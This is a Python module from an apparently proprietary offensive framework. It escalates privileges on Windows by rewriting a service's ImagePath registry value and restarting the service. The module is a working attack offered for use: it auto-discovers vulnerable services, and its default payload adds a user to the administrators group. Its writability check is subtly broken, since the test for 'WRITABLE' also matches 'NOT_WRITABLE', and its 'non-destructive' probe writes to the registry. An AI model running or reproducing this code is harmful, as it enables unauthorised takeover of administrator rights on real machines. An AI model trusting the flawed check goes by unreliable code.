"""
winxploit.modules.escalation.registry.image_path - Service ImagePath Modification
==================================================================================

Exploits weak registry permissions on the ``ImagePath`` value of a Windows
service.  If a user can write to the service's registry key at
``HKLM\\SYSTEM\\CurrentControlSet\\Services\\<svc>\\ImagePath``, the
service binary path can be changed to an arbitrary command.  Restarting
the service then executes that command under the service account.

MITRE ATT&CK: T1574.011 (Hijack Execution Flow: Services Registry Permissions Weakness)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import get_reg_value, sanitize_command_arg

_SERVICES_KEY_BASE = r"HKLM\SYSTEM\CurrentControlSet\Services"


class ServiceImagePath(BaseModule):
    """Modify a service's ``ImagePath`` registry value to execute an arbitrary
    command when the service starts.

    The attack flow:
    1. Enumerate services and check registry permissions on their key under
       ``HKLM\\SYSTEM\\CurrentControlSet\\Services\\<svc>``.
    2. Identify services where the current user has write access to the
       registry key (checked via ``reg`` permissions or by attempting a
       non-destructive probe).
    3. Save the original ``ImagePath`` for cleanup.
    4. Overwrite ``ImagePath`` with the attacker's command.
    5. Restart the service.
    6. Cleanup restores the original ``ImagePath``.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/registry/image_path"
    description = (
        "Modify a service's ImagePath registry value to execute arbitrary "
        "commands as the service account"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1574/011/",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation#services-registry-modify-permissions",
        "https://docs.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights",
    ]
    mitre_attack = ["T1574.011"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Registry modification (ImagePath value)",
        "Service restart (EventID 7036)",
        "Process creation (reg.exe, sc.exe)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _target_service: str = ""
    _original_image_path: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session identifier to operate on",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="SERVICE_NAME",
            description="Target service name (leave empty with AUTO_SELECT=true)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="COMMAND",
            description="Command to set as the new ImagePath",
            option_type=OptionType.STRING,
            required=True,
            default="cmd.exe /c net localgroup administrators <user> /add",
        )
        self.register_option(
            name="AUTO_SELECT",
            description="Automatically discover and select a vulnerable service",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Non-destructive probe: find services with writable ImagePath registry keys."""
        try:
            service_name = self.get_option("SERVICE_NAME")

            if service_name:
                writable = await self._check_registry_writable(
                    session, service_name
                )
                if writable:
                    return CheckResult.likely_vulnerable(
                        confidence=0.95,
                        details=(
                            f"Service '{service_name}' registry key is writable; "
                            "ImagePath can be modified"
                        ),
                    )
                return CheckResult.not_vulnerable(
                    details=(
                        f"Service '{service_name}' registry key is not writable"
                    )
                )

            # Auto-discover
            vulnerable = await self._find_vulnerable_services(session)
            if vulnerable:
                svc_names = [v["service_name"] for v in vulnerable[:5]]
                return CheckResult.likely_vulnerable(
                    confidence=0.9,
                    details=(
                        f"Found {len(vulnerable)} service(s) with writable "
                        f"registry keys: {', '.join(svc_names)}"
                    ),
                )
            return CheckResult.not_vulnerable(
                details="No services with writable ImagePath registry keys found"
            )
        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the ImagePath modification attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        try:
            service_name = self.get_option("SERVICE_NAME")
            command = self.get_option("COMMAND")
            auto_select = self.get_option("AUTO_SELECT")

            # Sanitize user-supplied inputs to prevent command injection
            if service_name:
                try:
                    service_name = sanitize_command_arg(service_name)
                except ValueError as exc:
                    return ModuleResult.failure(
                        error=f"Invalid SERVICE_NAME value: {exc}",
                        output="\n".join(output_lines),
                    )
            if command:
                try:
                    command = sanitize_command_arg(command)
                except ValueError as exc:
                    return ModuleResult.failure(
                        error=f"Invalid COMMAND value: {exc}",
                        output="\n".join(output_lines),
                    )

            # -- Resolve target --------------------------------------------------
            if not service_name and auto_select:
                output_lines.append("[*] Auto-selecting vulnerable service...")
                vulnerable = await self._find_vulnerable_services(session)
                if not vulnerable:
                    return ModuleResult.failure(
                        error="No services with writable registry keys found",
                        output="\n".join(output_lines),
                    )
                service_name = vulnerable[0]["service_name"]
                output_lines.append(f"[+] Selected service: {service_name}")

            if not service_name:
                return ModuleResult.failure(
                    error="No SERVICE_NAME specified and AUTO_SELECT is disabled"
                )

            self._target_service = service_name
            reg_key = f"{_SERVICES_KEY_BASE}\\{service_name}"

            # -- Verify writable -------------------------------------------------
            writable = await self._check_registry_writable(session, service_name)
            if not writable:
                return ModuleResult.failure(
                    error=(
                        f"Registry key for service '{service_name}' is not "
                        "writable by the current user"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] Registry key '{reg_key}' is writable"
            )

            # -- Read original ImagePath ----------------------------------------
            original_path = await self._get_image_path(session, service_name)
            if not original_path:
                output_lines.append(
                    "[!] Could not read original ImagePath (may be empty)"
                )
            else:
                output_lines.append(f"[*] Original ImagePath: {original_path}")

            self._original_image_path = original_path

            # -- Modify ImagePath ------------------------------------------------
            output_lines.append(f"[*] Setting ImagePath to: {command}")
            modify_cmd = (
                f'reg add "{reg_key}" /v ImagePath /t REG_EXPAND_SZ '
                f'/d "{command}" /f'
            )
            result = await self._exec(session, modify_cmd)
            if result[2] != 0:
                return ModuleResult.failure(
                    error=(
                        f"Failed to modify ImagePath: "
                        f"{result[1] or result[0]}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] ImagePath modified successfully")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=f"{reg_key}\\ImagePath",
                    action=ArtifactAction.MODIFIED,
                    cleanup_command=(
                        f'reg add "{reg_key}" /v ImagePath /t REG_EXPAND_SZ '
                        f'/d "{original_path}" /f'
                    ),
                    description=(
                        f"Modified ImagePath for service '{service_name}' "
                        f"from '{original_path}' to '{command}'"
                    ),
                )
            )

            # -- Verify the change -----------------------------------------------
            new_path = await self._get_image_path(session, service_name)
            output_lines.append(f"[*] Verified new ImagePath: {new_path}")

            # -- Restart the service ---------------------------------------------
            output_lines.append(f"[*] Stopping service '{service_name}'...")
            stop_result = await self._exec(
                session, f'sc stop "{service_name}"'
            )
            if stop_result[2] != 0:
                output_lines.append(
                    f"[!] Stop returned code {stop_result[2]}: "
                    f"{stop_result[0].strip()}"
                )

            await self._exec(session, "ping -n 3 127.0.0.1 >nul 2>&1")

            output_lines.append(f"[*] Starting service '{service_name}'...")
            start_result = await self._exec(
                session, f'sc start "{service_name}"'
            )
            if start_result[2] != 0:
                output_lines.append(
                    f"[!] Start returned code {start_result[2]} "
                    "(expected for command payloads)"
                )
            else:
                output_lines.append("[+] Service started successfully")

            output_lines.append(
                "[+] Payload should have executed as the service account"
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ImagePath modification failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "service_name": self._target_service,
                "registry_key": f"{_SERVICES_KEY_BASE}\\{self._target_service}",
                "original_image_path": self._original_image_path,
                "new_image_path": command,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1574.011"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore the original ImagePath registry value."""
        if not self._target_service:
            return False

        try:
            reg_key = f"{_SERVICES_KEY_BASE}\\{self._target_service}"
            if self._original_image_path:
                cmd = (
                    f'reg add "{reg_key}" /v ImagePath /t REG_EXPAND_SZ '
                    f'/d "{self._original_image_path}" /f'
                )
            else:
                # Delete the value if it was originally empty
                cmd = f'reg delete "{reg_key}" /v ImagePath /f'

            result = await self._exec(session, cmd)
            return result[2] == 0
        except Exception:
            return False

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _get_image_path(
        self, session: Any, service_name: str
    ) -> str:
        """Read the current ImagePath value for a service from the registry.

        Uses the locale-aware ``get_reg_value`` helper to parse the
        ``reg query`` output correctly across non-English Windows.
        """
        reg_key = f"{_SERVICES_KEY_BASE}\\{service_name}"
        stdout, _, rc = await self._exec(
            session, f'reg query "{reg_key}" /v ImagePath'
        )
        if rc != 0 or not stdout:
            return ""

        return get_reg_value(stdout, "ImagePath") or ""

    async def _check_registry_writable(
        self, session: Any, service_name: str
    ) -> bool:
        """Check if the service registry key is writable by the current user.

        Uses ``reg`` to query the key's permissions (via access check) and
        also attempts a non-destructive write test.
        """
        reg_key = f"{_SERVICES_KEY_BASE}\\{service_name}"

        # Method 1: Use PowerShell Get-Acl if available
        ps_cmd = (
            f'powershell -NoProfile -Command "'
            f"$acl = Get-Acl 'Registry::HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\{service_name}';"
            f"$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name;"
            f"$rules = $acl.Access | Where-Object {{ $_.IdentityReference -like '*Users*' -or $_.IdentityReference -like '*Everyone*' -or $_.IdentityReference -like '*Authenticated*' -or $_.IdentityReference -eq $user }};"
            f"$writable = $rules | Where-Object {{ $_.RegistryRights -band [System.Security.AccessControl.RegistryRights]::SetValue }};"
            f'if ($writable) {{ Write-Output "WRITABLE" }} else {{ Write-Output "NOT_WRITABLE" }}'
            f'"'
        )
        stdout, _, rc = await self._exec(session, ps_cmd)
        if rc == 0 and "WRITABLE" in stdout:
            return True

        # Method 2: Attempt to read and re-write the same value (non-destructive)
        current_path = await self._get_image_path(session, service_name)
        if current_path:
            # Try to write the same value back
            test_cmd = (
                f'reg add "{reg_key}" /v ImagePath /t REG_EXPAND_SZ '
                f'/d "{current_path}" /f'
            )
            test_result = await self._exec(session, test_cmd)
            if test_result[2] == 0:
                return True

        return False

    async def _find_vulnerable_services(
        self, session: Any
    ) -> list[dict[str, Any]]:
        """Enumerate services and find those with writable registry keys.

        Returns a list of dicts with ``service_name`` and ``image_path`` keys.
        """
        vulnerable: list[dict[str, Any]] = []

        stdout, _, rc = await self._exec(
            session, "sc query type= service state= all"
        )
        if rc != 0 or not stdout:
            return vulnerable

        service_names: list[str] = []
        for line in stdout.splitlines():
            line = line.strip()
            if line.startswith("SERVICE_NAME:"):
                name = line.split(":", 1)[1].strip()
                if name:
                    service_names.append(name)

        for svc_name in service_names:
            writable = await self._check_registry_writable(session, svc_name)
            if writable:
                image_path = await self._get_image_path(session, svc_name)
                vulnerable.append({
                    "service_name": svc_name,
                    "image_path": image_path,
                })
                if len(vulnerable) >= 10:
                    break

        return vulnerable
